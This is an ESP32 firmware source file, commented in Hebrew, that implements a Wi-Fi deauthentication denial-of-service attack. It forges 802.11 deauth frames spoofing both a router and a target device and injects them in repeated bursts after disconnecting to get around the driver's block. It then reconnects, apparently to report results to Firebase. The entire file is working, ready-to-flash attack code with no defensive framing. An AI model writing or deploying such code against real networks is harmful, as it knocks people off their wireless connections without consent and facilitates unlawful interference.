#include "attack.h"
#include <string.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_log.h"
#include "esp_wifi.h"
#include "wifi_connect.h" // כדי שנוכל להתחבר מחדש בסוף

static const char *TAG = "ATTACK_CORE";

// בניית חבילת 802.11 Deauth
// מבוסס על הקוד של הפרויקט ששלחת
static void fill_deauth_frame(uint8_t *buf, uint8_t *target_mac, uint8_t *source_mac, uint8_t *bssid, uint16_t reason) {
    // Frame Control: Deauthentication (0xC0)
    buf[0] = 0xC0; 
    buf[1] = 0x00; 
    
    // Duration
    buf[2] = 0x3A; 
    buf[3] = 0x01;

    // Destination (Target)
    memcpy(buf + 4, target_mac, 6);
    
    // Source (Router/AP)
    memcpy(buf + 10, source_mac, 6);
    
    // BSSID (Router)
    memcpy(buf + 16, bssid, 6);
    
    // Sequence Number (Fragment number 0, Sequence 0)
    buf[22] = 0x00;
    buf[23] = 0x00;
    
    // Reason Code (Fixed class 2 & 3 frames received from nonauthenticated STA)
    buf[24] = (uint8_t)reason;
    buf[25] = (uint8_t)(reason >> 8);
}

void attack_dos_start(attack_target_t *target, int duration_seconds) {
    ESP_LOGW(TAG, "Starting Attack Sequence...");

    // 1. שמירת ערוץ נוכחי וניתוק מהרשת (חובה כדי לעקוף את החסימה!)
    // הדרייבר לא מאפשר שליחת Management Frames בזמן חיבור כ-Station
    esp_wifi_disconnect(); 
    vTaskDelay(pdMS_TO_TICKS(500)); 

    // 2. מעבר למצב Promiscuous (האזנה/הזרקה)
    wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT };
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);
    
    // 3. מעבר לערוץ של המטרה (אם ידוע, אחרת נשארים בנוכחי)
    if (target->channel > 0) {
        esp_wifi_set_channel(target->channel, WIFI_SECOND_CHAN_NONE);
    }

    // הכנת חבילות
    uint8_t packet_ap_to_sta[26]; // הראוטר בועט את המכשיר
    uint8_t packet_sta_to_ap[26]; // המכשיר מתנתק מהראוטר (התחזות)
    
    // 0x0007 = Reason: Class 3 frame received from nonassociated STA
    fill_deauth_frame(packet_ap_to_sta, target->target_mac, target->ap_mac, target->ap_mac, 7);
    fill_deauth_frame(packet_sta_to_ap, target->ap_mac, target->target_mac, target->ap_mac, 7);

    ESP_LOGI(TAG, "injecting frames for %d seconds...", duration_seconds);

    // לולאת ההתקפה
    int packets_sent = 0;
    // נניח ששולחים כל 50ms, אז כפול 20 זה שניה אחת
    int loops = duration_seconds * 20; 

    for (int i = 0; i < loops; i++) {
        // שליחת צרורות
        for(int k=0; k<3; k++) {
            esp_wifi_80211_tx(ESP_IF_WIFI_STA, packet_ap_to_sta, sizeof(packet_ap_to_sta), true);
            esp_wifi_80211_tx(ESP_IF_WIFI_STA, packet_sta_to_ap, sizeof(packet_sta_to_ap), true);
            packets_sent += 2;
        }
        vTaskDelay(pdMS_TO_TICKS(50)); // דיליי כדי לא לתקוע את המעבד
    }

    ESP_LOGI(TAG, "Attack Finished. Sent %d packets.", packets_sent);

    // 4. ניקוי וחזרה למצב רגיל
    esp_wifi_set_promiscuous(false);
    
    // 5. חיבור מחדש ל-WiFi כדי לדווח לפיירבייס
    ESP_LOGI(TAG, "Reconnecting to WiFi...");
    esp_wifi_connect();
    
    // המתנה לחיבור (עד 10 שניות)
    int retry = 0;
    while (retry < 50) {
        wifi_ap_record_t ap_info;
        if (esp_wifi_sta_get_ap_info(&ap_info) == ESP_OK) {
            ESP_LOGI(TAG, "Reconnected successfully!");
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(200));
        retry++;
    }
}